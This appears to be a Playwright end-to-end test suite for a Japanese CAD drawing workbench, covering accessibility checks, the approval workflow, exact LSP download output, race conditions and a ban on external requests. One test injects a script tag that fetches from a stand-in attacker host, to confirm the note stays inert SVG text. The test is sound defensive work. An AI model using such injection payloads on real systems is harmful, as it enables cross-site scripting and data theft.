import test from "node:test";
import assert from "node:assert/strict";
import { spawn, execFileSync } from "node:child_process";
import { once } from "node:events";
import { mkdir, readFile } from "node:fs/promises";
import { fileURLToPath } from "node:url";
import { resolve } from "node:path";
import { chromium, expect } from "@playwright/test";
import AxeBuilder from "@axe-core/playwright";

const repo = fileURLToPath(new URL("../../../", import.meta.url));
const frontend = resolve(repo, "integrations/openui");
async function environment(t) {
  const runtime = process.env.WORKBENCH_ROOT || repo;
  const env = { ...process.env };
  delete env.PYTHONPATH;
  delete env.PYTHONHOME;
  const server = spawn(
    "python3",
    [
      "-m",
      "integrations.workbench",
      "--assets",
      resolve(runtime, "integrations/openui/dist"),
    ],
    { cwd: runtime, env, stdio: ["ignore", "pipe", "pipe"] },
  );
  t.after(async () => {
    server.kill("SIGINT");
    await Promise.race([
      once(server, "exit"),
      new Promise((r) => setTimeout(r, 1500)),
    ]);
    if (server.exitCode === null) server.kill("SIGKILL");
  });
  const url = await new Promise((done, reject) => {
    let text = "";
    const timer = setTimeout(
      () => reject(new Error("workbench startup timeout")),
      10000,
    );
    server.stdout.on("data", (chunk) => {
      text += chunk;
      if (text.includes("\n")) {
        clearTimeout(timer);
        done(text.split("\n")[0]);
      }
    });
    server.on("error", reject);
    server.on("exit", () => {
      clearTimeout(timer);
      reject(new Error("workbench startup failed"));
    });
  });
  const browser = await chromium.launch(
    process.env.CHROMIUM_PATH
      ? { executablePath: process.env.CHROMIUM_PATH }
      : {},
  );
  t.after(() => browser.close());
  const context = await browser.newContext({
    viewport: { width: 1440, height: 1000 },
  });
  const page = await context.newPage();
  const external = [];
  page.on("request", (request) => {
    if (
      !request.url().startsWith(new URL(url).origin) &&
      !request.url().startsWith("blob:")
    )
      external.push(request.url());
  });
  try {
    await page.goto(url);
  } catch {
    throw new Error("could not open workbench session"); // do not echo the fragment token
  }
  await expect(
    page.getByRole("heading", { name: "DrawingSpec 製図ワークベンチ" }),
  ).toBeVisible();
  assert.equal(
    page.url().includes("#"),
    false,
    "session token must be removed from browser history",
  );
  t.after(() =>
    assert.deepEqual(
      external,
      [],
      "no external scripts, images or connections",
    ),
  );
  return { page, url };
}
async function savePreview(page) {
  await page.getByRole("button", { name: "新しい版として保存" }).click();
  await expect(page.getByRole("status")).toContainText("CANDIDATE");
  await page
    .getByRole("button", { name: "プレビュー生成", exact: true })
    .click();
  await expect(
    page.getByRole("img", { name: "検証したrevisionの図面プレビュー" }),
  ).toBeVisible();
  await expect(page.getByRole("status")).toContainText("PREVIEWED");
}
async function checkRequirements(page) {
  for (const label of [
    "寸法・穴数を要求と照合した",
    "中心位置・尺度・画層を照合した",
    "単位と未確定条件を確認した",
    "警告・差分・診断を確認した",
  ])
    await page.getByRole("checkbox", { name: label, exact: true }).check();
  await page.getByRole("button", { name: "要求確認を記録" }).click();
}

test("V-01/03/06/09: fixed shell, OpenUI fixture, keyboard/axe and approved exact LSP download", async (t) => {
  const { page } = await environment(t);
  await page.keyboard.press("Tab");
  await expect(page.getByRole("combobox", { name: "採点基準" })).toBeFocused();
  await savePreview(page);
  await page
    .getByRole("checkbox", { name: "任意のOpenUI固定fixtureを表示" })
    .check();
  await expect(
    page.getByRole("region", { name: "OpenUI 確認項目" }),
  ).toBeVisible();
  const accessibility = await new AxeBuilder({ page })
    .withTags(["wcag2a", "wcag2aa", "wcag21aa"])
    .analyze();
  assert.deepEqual(
    accessibility.violations.map((v) => ({ id: v.id, impact: v.impact })),
    [],
  );
  await checkRequirements(page);
  await expect(page.getByRole("status")).toContainText("REVIEWED");
  await page
    .getByRole("checkbox", { name: "この版のプレビューを目視確認した" })
    .check();
  await page.getByRole("button", { name: "この版を明示承認" }).click();
  await expect(
    page.getByRole("button", { name: "承認版のLSPを生成" }),
  ).toBeEnabled();
  await page.getByRole("button", { name: "承認版のLSPを生成" }).click();
  const waiting = page.waitForEvent("download");
  await page.getByRole("button", { name: "LSPをダウンロード" }).click();
  const download = await waiting;
  const content = await readFile(await download.path());
  assert.deepEqual(
    content,
    execFileSync(resolve(repo, "bin/autolispc"), [
      "build",
      resolve(repo, "evals/tasks/01-base-plate/reference.json"),
    ]),
  );
  await mkdir(resolve(frontend, "test-results"), { recursive: true });
  await page.screenshot({
    path: resolve(frontend, "test-results/workbench.png"),
    fullPage: true,
  });
  const spec = JSON.parse(
    await page.getByRole("textbox", { name: "図面仕様JSON" }).inputValue(),
  );
  spec.entities.find((e) => e.type === "circle").center[0] += 1;
  await page
    .getByRole("textbox", { name: "図面仕様JSON" })
    .fill(JSON.stringify(spec));
  await expect(
    page.getByRole("button", { name: "承認版のLSPを生成" }),
  ).toBeDisabled();
  await savePreview(page);
  await checkRequirements(page);
  await expect(
    page
      .getByRole("alert")
      .filter({ hasText: "independent fixture requirements do not match" }),
  ).toBeVisible();
  await expect(
    page.getByRole("button", { name: "この版を明示承認" }),
  ).toBeDisabled();
});

test("V-04: a delayed old preview never confirms edited input", async (t) => {
  const { page } = await environment(t);
  await page.getByRole("button", { name: "新しい版として保存" }).click();
  await expect(page.getByRole("status")).toContainText("CANDIDATE");
  let release;
  let ready;
  const received = new Promise((r) => (ready = r)),
    blocked = new Promise((r) => (release = r));
  await page.route("**/api/action", async (route) => {
    if (route.request().postDataJSON().action !== "preview")
      return route.continue();
    const response = await route.fetch();
    ready();
    await blocked;
    await route.fulfill({ response });
  });
  await page
    .getByRole("button", { name: "プレビュー生成", exact: true })
    .click();
  await received;
  const field = page.getByRole("textbox", { name: "図面仕様JSON" });
  await field.fill((await field.inputValue()) + "\n");
  release();
  await expect(
    page.getByRole("button", { name: "新しい版として保存" }),
  ).toBeEnabled();
  await expect(page.getByRole("status")).toContainText("未保存");
  await expect(
    page.getByRole("button", { name: "この版を明示承認" }),
  ).toBeDisabled();
  await expect(page.getByRole("img")).toHaveCount(0);
});

test("V-06: script-looking notes remain SVG text, no script or external request", async (t) => {
  const { page } = await environment(t);
  const field = page.getByRole("textbox", { name: "図面仕様JSON" });
  const spec = JSON.parse(await field.inputValue());
  spec.entities.push({
    type: "text",
    at: [0, 0],
    height: 3.5,
    text: "<script>fetch('https://attacker.invalid')</script>",
    layer: "OUTLINE",
  });
  await field.fill(JSON.stringify(spec));
  await savePreview(page);
  assert.equal(await page.locator("script:not([src])").count(), 0);
  await expect(
    page.getByRole("button", { name: "承認版のLSPを生成" }),
  ).toBeDisabled();
});
